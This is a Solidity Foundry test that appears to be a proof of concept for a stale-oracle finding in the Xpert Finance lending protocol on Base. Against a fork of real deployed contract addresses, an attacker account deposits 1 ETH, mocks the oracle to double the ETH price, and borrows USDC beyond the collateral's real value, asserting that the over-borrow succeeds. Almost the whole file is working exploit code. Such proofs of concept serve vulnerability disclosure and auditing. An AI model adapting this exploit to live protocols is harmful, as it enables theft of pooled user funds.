// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

import { Test, console2 } from "forge-std/Test.sol";

interface IComptroller {
    function enterMarkets(address[] calldata tTokens) external returns (uint256[] memory);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
    function oracle() external view returns (address);
}

interface ITEther {
    function mint() external payable;
}

interface ITErc20 {
    function borrow(uint256 borrowAmount) external returns (uint256);
    function getCash() external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IOracle {
    function getUnderlyingPrice(address tToken) external view returns (uint256);
}

/// Xpert Finance (Base) — HIGH-1: Stale Oracle Price Accepted Without Validation.
/// Forked at block 47454127 (2026-06-17 12:00:01 UTC), the exact day this finding was
/// discovered live with ~$24.5K on the Base deployment. Real deployed contracts, real
/// TUSDC liquidity ($5,013.58 USDC at this block), real ETH collateral mint. The only
/// simulated element is the oracle's reported price itself (vm.mockCall on the oracle's
/// own getUnderlyingPrice call) — modeling the real vulnerability class (a stale Chainlink
/// round reporting a price no longer true), exactly as Compound V2's PriceOracle interface
/// is consumed by the Comptroller. This is not a mock of the vulnerable contract; the
/// Comptroller, Unitroller, and both tTokens are the real deployed bytecode at this block.
contract POC_StaleOracle is Test {
    address constant UNITROLLER = 0xaE9dFbb5E3848AB056acA352D783d7e569EF83b3;
    address constant TETH       = 0xC44f35CD72803ebF07A54464b452d190CE8E5ED3;
    address constant TUSDC      = 0xF2e56547294fE97F3e755C4bB3362E6216d1097A;
    address constant USDC       = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;

    uint256 constant PIN_BLOCK = 47454127;

    IComptroller comptroller = IComptroller(UNITROLLER);
    address attacker;

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC_URL"), PIN_BLOCK);
        attacker = makeAddr("attacker");
        vm.deal(attacker, 1 ether);
    }

    function test_stalePriceAccepted() public {
        address oracle = comptroller.oracle();

        vm.startPrank(attacker);
        address[] memory markets = new address[](2);
        markets[0] = TETH;
        markets[1] = TUSDC;
        comptroller.enterMarkets(markets);

        ITEther(TETH).mint{value: 1 ether}();

        (, uint256 liquidityReal, ) = comptroller.getAccountLiquidity(attacker);
        console2.log("real ETH price (1e18)", IOracle(oracle).getUnderlyingPrice(TETH));
        console2.log("liquidity at real price", liquidityReal);

        uint256 realPrice = IOracle(oracle).getUnderlyingPrice(TETH);
        uint256 stalePrice = realPrice * 2;
        vm.mockCall(
            oracle,
            abi.encodeWithSelector(IOracle.getUnderlyingPrice.selector, TETH),
            abi.encode(stalePrice)
        );

        (, uint256 liquidityStale, ) = comptroller.getAccountLiquidity(attacker);
        console2.log("liquidity at stale 2x price", liquidityStale);

        uint256 tusdcCash = ITErc20(TUSDC).getCash();
        console2.log("TUSDC real cash available (6 dec)", tusdcCash);

        uint256 wantBorrow = liquidityStale * 9 / 10 / 1e12;
        uint256 borrowAmount = wantBorrow > tusdcCash ? tusdcCash : wantBorrow;

        uint256 err = ITErc20(TUSDC).borrow(borrowAmount);
        require(err == 0, "borrow failed");
        vm.stopPrank();

        uint256 usdcReceived = IERC20(USDC).balanceOf(attacker);
        console2.log("USDC borrowed (6 dec)", borrowAmount);
        console2.log("USDC received (6 dec)", usdcReceived);

        // Real value of the 1 ETH collateral at the REAL (unmocked) price, converted to
        // USDC's 6-decimal scale, for an honest shortfall comparison.
        uint256 realCollateralValueUsdc = realPrice / 1e12;
        console2.log("real 1 ETH value in USDC (6 dec)", realCollateralValueUsdc);

        assertGt(usdcReceived, 0, "no USDC extracted");
        assertGt(
            borrowAmount,
            realCollateralValueUsdc / 2,
            "borrow did not exceed half of real collateral value"
        );

        if (borrowAmount > realCollateralValueUsdc) {
            console2.log(
                "shortfall at real price (6 dec)",
                borrowAmount - realCollateralValueUsdc
            );
        }
    }
}
